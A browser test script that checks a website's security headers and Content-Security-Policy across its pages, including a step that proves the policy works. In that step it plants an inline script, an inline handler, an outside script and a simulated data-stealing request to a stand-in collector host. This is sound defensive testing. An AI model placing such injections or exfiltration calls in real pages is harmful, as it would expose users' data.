// The security headers in vercel.json, tried on the real pages in a real browser. Nothing leaves this computer.
//   1. the file itself: up to date with the pages, no header set twice, redirects, the headers each address gets
//   2. every page is opened from a local server that applies vercel.json; any violation report or console error fails the run
//   3. proof that the policy works: a planted inline script, inline handler, outside script and outside request are all reported by the
//      header in vercel.json, and all refused by the same policy when it is enforced (so the later switch is already tried here)
//   4. the site's own browser tests for the main flows are run again with the same headers on every page they open
// Run: node tests/csp.e2e.mjs          (CSP_FULL=1 repeats ALL other tests/*.e2e.mjs under the headers, several minutes)
//      CSP_PORT=4216 picks the port of step 2.
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { PAGES, OTHER, ROOT, compile, headersFor, isCurrent, loadConfig, ENFORCE, cspName, policyFor, readHtml, redirectFor, startServer, unknownHosts, withPolicies } from '../scripts/csp-inventory.mjs';

const SELF = fileURLToPath(import.meta.url);
const config = loadConfig();
const CSP = cspName().toLowerCase(); // the report-only header today
const REPORT = '/__csp-report';

if (process.env.CSP_PRELOAD_LOG) preload(process.env.CSP_PRELOAD_LOG); else await main();

/** Loaded inside another test file (node --import): its local web server then sends vercel.json's headers, and the browser reports every
 *  violation back to that server, which writes it to `log`. */
function preload(log) {
  const real = http.createServer;
  http.createServer = function (...args) {
    const listener = args.pop();
    return real.call(http, ...args, (req, res) => {
      const p = decodeURIComponent(new URL(req.url, 'http://x').pathname).replace(/^\/everyspace(?=\/)/, ''); // some suites serve the site in a folder, like GitHub Pages
      if (p === REPORT) { let b = ''; req.on('data', (c) => { b += c; }); req.on('end', () => { fs.appendFileSync(log, `${b}\n`); res.writeHead(204); res.end(); }); return; }
      const h = headersFor(p, config);
      // the two test-only pages that mount Host Console parts get the Host Console policy plus their own inline blocks
      if (/^\/tests\/.*\.html$/.test(p)) h[CSP] = policyFor(PAGES.find((x) => x.id === 'host'), [p.slice(1)]);
      if (h[CSP]) h[CSP] += `; report-uri ${REPORT}`;
      for (const [k, v] of Object.entries(h)) res.setHeader(k, v);
      if (p.endsWith('/') || p.endsWith('.html')) fs.appendFileSync(log, `{"page":${JSON.stringify(p)}}\n`);
      listener(req, res);
    });
  };
}

async function main() {
  const { launchBrowser, browserName } = await import('./support/browser.mjs');
  const failures = []; const check = (ok, msg) => { console.log(`${ok ? 'ok  ' : 'FAIL'} ${msg}`); if (!ok) failures.push(msg); };

  // ---------------------------------------------------------------- 1. the file
  check(isCurrent(config), 'vercel.json matches the pages (if not: node scripts/csp-inventory.mjs --write)');
  for (const p of PAGES) check(!unknownHosts(p).length, `${p.id}: every service address in the code is in the policy ${unknownHosts(p).join(', ')}`);
  for (const f of [...PAGES.map((p) => p.file), ...OTHER.files]) check(!readHtml(f).handlers.length, `${f}: no inline event handler`);
  const paths = ['/', '/index.html', '/estimate/', '/estimate/index.html', '/host/', '/host/index.html', '/host/reset/', '/host/reset/index.html', '/host/connected/', '/host/connected/index.html', '/404.html', '/everyspace.html', '/no/such/page', '/hostel', '/host',
    '/core/revenue.js', '/estimate/app.css', '/assets/home-lot-map.svg'];
  for (const p of paths) {
    let h = null; try { h = headersFor(p, config); } catch (e) { check(false, e.message); continue; }
    const csp = config.headers.filter((r) => compile(r.source).test(p) && r.headers.some((x) => /^content-security-policy/i.test(x.key))).length;
    check(csp === 1 && CSP in h && h['x-content-type-options'] === 'nosniff' && h['x-frame-options'] === 'DENY' && /max-age=\d{8}/.test(h['strict-transport-security']) && h['cross-origin-opener-policy'] === 'same-origin'
      && h['referrer-policy'] === (/^\/host(\/|$)/.test(p) ? 'no-referrer' : 'strict-origin-when-cross-origin') && h['cache-control'] === (p.startsWith('/assets/') ? 'public, max-age=86400, stale-while-revalidate=604800' : 'no-cache'),
    `${p}: one policy and the right headers`);
    check(!/script-src[^;]*'unsafe-(inline|eval)'/.test(h[CSP]), `${p}: no unsafe-inline or unsafe-eval for scripts`);
  }

  // ---------------------------------------------------------------- 2. every page
  const { server, origin } = await startServer({ port: Number(process.env.CSP_PORT || 0), config });
  const strict = await startServer({ config: withPolicies(config, true) }); // the same policies, enforced
  const browser = await launchBrowser();
  const HOST_JS = 'window.supabase = { createClient: () => ({ auth: { getSession: async () => ({ data: { session: null } }), onAuthStateChange: (f) => { Promise.resolve().then(() => f("INITIAL_SESSION", null)); return { data: { subscription: { unsubscribe() {} } } }; } } }) };';
  /** A page with every outside request answered here. `bad` collects violations, page errors and console errors. */
  async function open(url, { ready, act, from = origin } = {}) {
    const ctx = await browser.newContext(); const page = await ctx.newPage(); const bad = []; const asked = new Set();
    await page.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', (e) => window.__csp.push(`${e.effectiveDirective} ${e.blockedURI} ${e.sample}`)); });
    page.on('pageerror', (e) => bad.push(`page error: ${e}`));
    page.on('console', (m) => { if (m.type() === 'error' && !/status of 404/.test(m.text())) bad.push(m.text()); }); // 404: the answers below, and the not-found page itself
    await ctx.route('**/*', (route) => { const u = route.request().url();
      if (u.startsWith(from) || /^(data|blob):/.test(u)) return route.continue();
      asked.add(new URL(u).hostname);
      if (u.includes('/supabase-js@')) return route.fulfill({ contentType: 'text/javascript', body: HOST_JS });
      return route.fulfill({ status: 404, headers: { 'access-control-allow-origin': '*' }, contentType: 'application/json', body: '{}' }); });
    const res = await page.goto(from + url);
    if (ready) await page.waitForSelector(ready, { timeout: 20000 });
    await page.waitForTimeout(500);
    const out = act ? await act(page) : null;
    const csp = await page.evaluate(() => window.__csp ?? []);
    await ctx.close();
    return { status: res.status(), url: res.url(), bad: [...bad, ...csp.map((c) => `policy: ${c}`)], asked, out };
  }
  const scan = (address, lat, lng) => `/estimate/#address=${encodeURIComponent(address)}&lat=${lat}&lng=${lng}&precision=rooftop&source=Photon`;
  try {
    for (const [name, url, o, status = 200] of [
      ['home', '/', { ready: '#home-form' }],
      ['home, address typed and sent', '/', { ready: '#home-form', act: async (page) => { await page.fill('#address', '200 Sample Ave, Los Angeles, CA 90066'); await page.waitForTimeout(1500); await page.press('#address', 'Escape'); await page.click('#home-form button[type=submit]'); await page.waitForURL(/\/estimate\//); await page.waitForTimeout(500); } }],
      ['estimator', '/estimate/', { ready: '#address-form' }],
      ['estimator, Los Angeles address', scan('200 Sample Ave, Los Angeles, CA 90066', 34.01, -118.43), { act: (page) => page.waitForTimeout(9000) }],
      ['estimator, Texas address (nationwide lookups)', scan('100 Example St, Dallas, TX 75201', 32.78, -96.8), { act: (page) => page.waitForTimeout(9000) }],
      ['Host Console, signed out', '/host/', { ready: '#authForm' }],
      ['Host Console, create account and reset forms', '/host/', { ready: '#authForm', act: async (page) => { await page.click('a[data-act=authmode]:not([data-mode])'); await page.click('a[data-act=authmode]:not([data-mode])'); await page.click('a[data-mode=reset]'); await page.waitForSelector('#resetForm'); } }],
      ['reset page', '/host/reset/', { ready: '#resetForm' }],
      ['connection return page', '/host/connected/', { ready: '#status', act: (page) => page.waitForTimeout(1000) }],
      ['not-found page', '/no/such/page', { ready: '#home' }, 404],
    ]) {
      const r = await open(url, o).catch((e) => ({ bad: [String(e.message).split('\n')[0]], asked: new Set() }));
      check(!r.bad.length && r.status === status, `${name}: no violation, no console error${r.bad.length ? `\n       ${r.bad.join('\n       ')}` : ''}${r.status === status ? '' : ` (status ${r.status})`}${r.asked.size ? ` [asked ${r.asked.size} outside service(s)]` : ''}`);
    }
    for (const p of ['/host', '/estimate', '/host/reset', '/host/connected']) {
      const r = await fetch(`${origin}${p}?a=1`, { redirect: 'manual' });
      check(r.status === 307 && r.headers.get('location') === `${p}/?a=1` && !redirectFor(`${p}/`, config), `${p} goes to ${p}/ (307), and ${p}/ stays put`);
    }
    // everyspace.html leaves for the old demo at once, so its policy is checked on a copy of its style only
    check(headersFor('/everyspace.html', config)[CSP].includes(policyFor(OTHER).match(/style-src [^;]*/)[0]), 'everyspace.html: its style block is in the policy');

    // ---------------------------------------------------------------- 3. the policy really blocks
    for (const [name, url, ready] of [['home', '/', '#home-form'], ['estimator', '/estimate/', '#address-form'], ['Host Console', '/host/', '#authForm'], ['reset page', '/host/reset/', '#resetForm']]) for (const enforced of ENFORCE ? [true] : [false, true]) {
      const r = await open(url, { from: enforced ? strict.origin : origin, ready, act: (page) => page.evaluate(async () => {
        const s = document.createElement('script'); s.textContent = 'window.__ran1 = 1'; document.body.append(s);
        const d = document.createElement('div'); d.innerHTML = '<img src="data:," onerror="window.__ran2 = 1">'; document.body.append(d);
        const x = document.createElement('script'); x.src = 'https://cdn.jsdelivr.net/npm/other-package@1.0.0/index.js'; document.body.append(x);
        const sent = await fetch('https://collector.example/?stolen=1').then(() => true, () => false);
        await new Promise((ok) => setTimeout(ok, 400));
        return { ran: Boolean(window.__ran1 || window.__ran2), sent, framed: document.querySelectorAll('iframe').length };
      }) });
      const kinds = ['script-src-elem', 'script-src-attr', 'connect-src'].filter((k) => r.bad.some((b) => b.startsWith(`policy: ${k}`)));
      if (enforced) check(!r.out.ran && !r.out.sent && kinds.length === 3 && !r.asked.has('collector.example'), `${name}, policy enforced: planted script, handler, outside script and outside request are all refused`);
      else check(r.out.ran && kinds.length === 3, `${name}, report-only: the same four are reported, and nothing is blocked`);
    }
  } finally { await browser.close(); server.close(); strict.server.close(); }

  // ---------------------------------------------------------------- 4. the site's own flows, with the headers on
  const all = fs.readdirSync(path.join(ROOT, 'tests')).filter((f) => f.endsWith('.e2e.mjs') && f !== path.basename(SELF)).sort();
  const core = ['address-suggest', 'handover', 'home', 'host-add-property', 'host-nav', 'host-photos', 'host-places', 'navigation', 'property-specific', 'signin'].map((n) => `${n}.e2e.mjs`);
  const suites = process.env.CSP_FULL ? all : core.filter((f) => all.includes(f));
  if (browserName !== 'chromium') console.log(`skip the other suites: violation reports are only read from chromium (this is ${browserName})`);
  else for (const f of suites) {
    const log = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'es-csp-')), 'log');
    const r = spawnSync(process.execPath, ['--import', SELF, path.join(ROOT, 'tests', f)], { cwd: ROOT, encoding: 'utf8', maxBuffer: 1 << 28, env: { ...process.env, CSP_PRELOAD_LOG: log } });
    const lines = fs.existsSync(log) ? fs.readFileSync(log, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)) : [];
    fs.rmSync(path.dirname(log), { recursive: true, force: true });
    const pages = lines.filter((l) => l.page).length;
    const bad = [...new Set(lines.filter((l) => l['csp-report']).map((l) => l['csp-report']).map((v) => `${v['document-uri']}: ${v['effective-directive'] ?? v['violated-directive']} ${v['blocked-uri']} line ${v['line-number'] ?? '?'}`))];
    check(!bad.length && pages > 0, `${f}: ${pages} page load(s) under the headers, ${bad.length} violation(s)${bad.length ? `\n       ${bad.slice(0, 8).join('\n       ')}` : ''}`);
    check(r.status === 0, `${f}: still passes with the headers on${r.status === 0 ? '' : `\n${`${r.stdout}\n${r.stderr}`.split('\n').filter((l) => /FAIL|Error|policy/i.test(l)).slice(0, 12).join('\n')}`}`);
  }

  console.log(failures.length ? `\n${failures.length} check(s) failed` : '\ncsp e2e: all checks passed, 0 policy violations');
  assert.equal(failures.length, 0, failures.join('\n'));
}
